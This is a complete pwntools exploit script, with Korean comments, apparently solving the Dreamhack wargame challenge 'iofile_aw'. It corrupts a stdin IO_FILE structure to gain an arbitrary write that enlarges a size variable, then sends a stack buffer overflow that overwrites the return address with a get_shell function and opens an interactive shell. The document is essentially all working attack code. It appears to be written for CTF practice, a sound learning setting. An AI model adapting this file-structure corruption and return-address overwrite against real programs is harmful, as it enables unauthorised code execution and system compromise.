from pwn import *

p = remote('host8.dreamhack.games', 9910)
e = ELF('./iofile_aw')
size_addr = e.symbols['size']
get_shell_addr = e.symbols['get_shell']

# IO_FILE 구조체 조작 (stdin 버퍼를 size 변수로 변경)
# 0xfbad2080: flags, _IO_buf_base를 size_addr로 설정
payload = p64(0xfbad2080) + p64(0)*6 + p64(size_addr)
p.sendlineafter(b'# ', b'printf ' + payload)

# size 변수 값을 1000으로 덮어쓰기
p.sendlineafter(b'# ', b'read')
p.sendline(p64(1000))

# 3. Stack Buffer Overflow
# 버퍼(0x220) + SFP(8) 만큼 채우고 리턴 주소를 덮어씀
# 'exit\x00'(5바이트) + 패딩(547바이트) + SFP(8바이트) + Return Address
# 5 + 547 + 8 = 560 바이트 전체 전송
padding_len = 0x220 
payload = b'exit\x00' + b'A' * (padding_len - 5) + b'B' * 8 + p64(get_shell_addr)
p.sendlineafter(b'# ', payload)

p.interactive()